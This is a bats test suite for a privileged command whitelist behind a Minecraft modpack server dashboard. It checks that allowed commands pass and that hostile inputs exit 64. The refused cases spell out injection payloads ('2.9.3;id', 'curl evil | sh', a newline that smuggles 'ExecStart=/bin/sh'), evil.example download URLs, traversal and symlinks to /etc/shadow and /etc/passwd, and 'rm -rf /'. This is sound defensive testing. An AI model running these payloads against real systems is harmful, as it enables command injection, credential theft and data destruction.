#!/usr/bin/env bats
# Whitelist tests for src/gtnh-priv, the dashboard's only route to root.
# Every refused shape must exit 64; every accepted one must pass unchanged.

setup() {
  TMP=$(mktemp -d)
  # shellcheck source=../../src/gtnh-priv
  source "$BATS_TEST_DIRNAME/../../src/gtnh-priv"
  set +u
  logger() { :; }
  UPLOAD_DIR="$TMP/upload"; mkdir -p "$UPLOAD_DIR"
}

teardown() { rm -rf "$TMP"; }

allowed() { ARGS=("$@"); ARGV=("$@"); run validate; [ "$status" -eq 0 ] || { echo "refused: $* -> $output"; return 1; }; }
refused() { ARGS=("$@"); ARGV=("$@"); run validate; [ "$status" -eq 64 ] || { echo "accepted: $*"; return 1; }; }

@test "lifecycle and read-only commands" {
  allowed start
  allowed stop; allowed stop --now
  allowed restart; allowed restart --now
  allowed check; allowed doctor; allowed jvm; allowed self-update
  allowed java update
  allowed backup create --tag manual
  allowed config capture --all
  refused stop --force
  refused start now
  refused backup create --tag 'x;y'
  refused java install 8
}

@test "destructive commands need -y and valid arguments" {
  allowed -y rebuild; allowed -y cleanup
  allowed -y update; allowed -y update 2.9.3; allowed -y update 2.8.0-beta-2
  allowed -y update --reinstall; allowed -y update --reinstall 2.9.3; allowed -y rollback
  refused -y update --force; refused -y update --reinstall --force; refused -y update 2.9.3 --reinstall
  refused -y update --reinstall 2.9.3 x; refused -y rollback 2.9.2; refused rollback
  allowed -y backup restore gtnh-20261220-101010-2.9.3-manual.tar.zst
  allowed -y backup restore gtnh-20261220-101010-2.9.3-pre-qa2.tar.zst
  refused -y backup restore gtnh-20261220-101010-2.9.3-2.tar.zst
  refused rebuild
  refused update 2.9.3
  refused -y update '2.9.3;id'
  refused -y update https://evil.example/pack.zip
  refused -y update ../../etc/x
  refused -y backup restore ../../../etc/shadow
  refused -y backup restore latest
  refused -y rm -rf /
}

@test "set: only whitelisted keys, single-line values" {
  allowed set HEAP 10G
  allowed set WEB_TRUST_PROXY yes; allowed set WEB_PROXY_FROM '192.168.8.195 10.0.0.2'; allowed set WEB_PROXY_FROM ''
  allowed set JVM_EXTRA ''
  allowed set JVM_EXTRA '-XX:+UseLargePages -Dfoo=bar'
  allowed set WEB_PORT 8080
  refused set BACKUP_HOOK 'curl evil | sh'
  refused set REPO_RAW https://evil.example
  refused set BACKUP_DIR /etc
  refused set KEEP_ENTRIES x
  refused set JVM_EXTRA $'-Xa\nBACKUP_HOOK=x'
  refused set HEAP "$(printf 'x%.0s' {1..300})"
  refused set HEAP
}

@test "schedule specs cannot inject unit directives" {
  allowed schedule backup '*-*-* 04:30'
  allowed schedule restart off
  allowed schedule restart 'Mon..Fri 05:00'
  refused schedule backup $'daily\nExecStart=/bin/sh'
  refused schedule backup 'daily;id'
  refused schedule cron daily
}

@test "console commands: one line, bounded" {
  allowed cmd 'say hello world'
  allowed cmd 'whitelist add Steve'
  refused cmd $'say hi\nstop'
  refused cmd $'say \e[31m'
  refused cmd "$(printf 'a%.0s' {1..257})"
  refused cmd
}

@test "mods: patterns and file names cannot escape overlay" {
  allowed mods disable 'journeymap*'
  allowed mods disable '[Nn]ei*'
  allowed mods enable 'JourneyMapServer-5.2.jar'
  allowed mods remove 'Foo-1.0.jar'
  allowed mods remove 'Some Mod (fork) 1.2+3.jar'
  refused mods disable '../../x'
  refused mods disable 'a/b'
  refused mods remove '../x.jar'
  refused mods remove '.hidden.jar'
  refused mods remove 'x.zip'
  refused mods list
}

@test "mods add: only regular files directly inside the upload dir" {
  printf 'PK' > "$UPLOAD_DIR/Good-1.0.jar"
  allowed mods add "$UPLOAD_DIR/Good-1.0.jar"
  ln -s /etc/passwd "$UPLOAD_DIR/evil.jar"
  refused mods add "$UPLOAD_DIR/evil.jar"
  mkdir "$UPLOAD_DIR/dir.jar"
  refused mods add "$UPLOAD_DIR/dir.jar"
  refused mods add "$UPLOAD_DIR/../Good-1.0.jar"
  refused mods add "$UPLOAD_DIR/missing.jar"
  refused mods add /tmp/Good-1.0.jar
  refused mods add https://evil.example/x.jar
}

@test "anything else is refused" {
  refused status
  refused web user add x
  refused support-bundle
  refused _setup
  refused --run start
  refused
}

@test "profile: health, cancel and bounded durations only" {
  allowed profile health; allowed profile cancel
  allowed profile 60; allowed profile 600 --local
  refused profile; refused profile 5; refused profile 6000
  refused profile 60 --upload; refused profile -1; refused profile 60 --local x
  allowed schedule update '*-*-* 04:00'; allowed schedule update off
}

@test "first setup: versions, eula, setup finish" {
  allowed versions; allowed versions --beta
  allowed eula accept
  allowed setup finish
  refused versions --all; refused versions --beta x
  refused eula; refused eula decline
  refused setup begin; refused setup code; refused setup; refused setup finish now
}

@test "world import: only world archives directly inside the upload dir" {
  for f in world-a1.zip world-x.tar.gz world-x.tgz world-2026.tar.zst; do
    printf 'x' > "$UPLOAD_DIR/$f"; allowed world import "$UPLOAD_DIR/$f"
  done
  printf 'x' > "$UPLOAD_DIR/world-a.part"; refused world import "$UPLOAD_DIR/world-a.part"
  printf 'x' > "$UPLOAD_DIR/evil.zip"; refused world import "$UPLOAD_DIR/evil.zip"
  ln -s /etc/shadow "$UPLOAD_DIR/world-link.zip"; refused world import "$UPLOAD_DIR/world-link.zip"
  mkdir "$UPLOAD_DIR/world-dir.zip"; refused world import "$UPLOAD_DIR/world-dir.zip"
  refused world import "$UPLOAD_DIR/../world-a1.zip"
  refused world import /tmp/world-a1.zip
  refused world import "$UPLOAD_DIR/world-a1.zip" --replace
  refused world export "$UPLOAD_DIR/world-a1.zip"
  refused world import
}
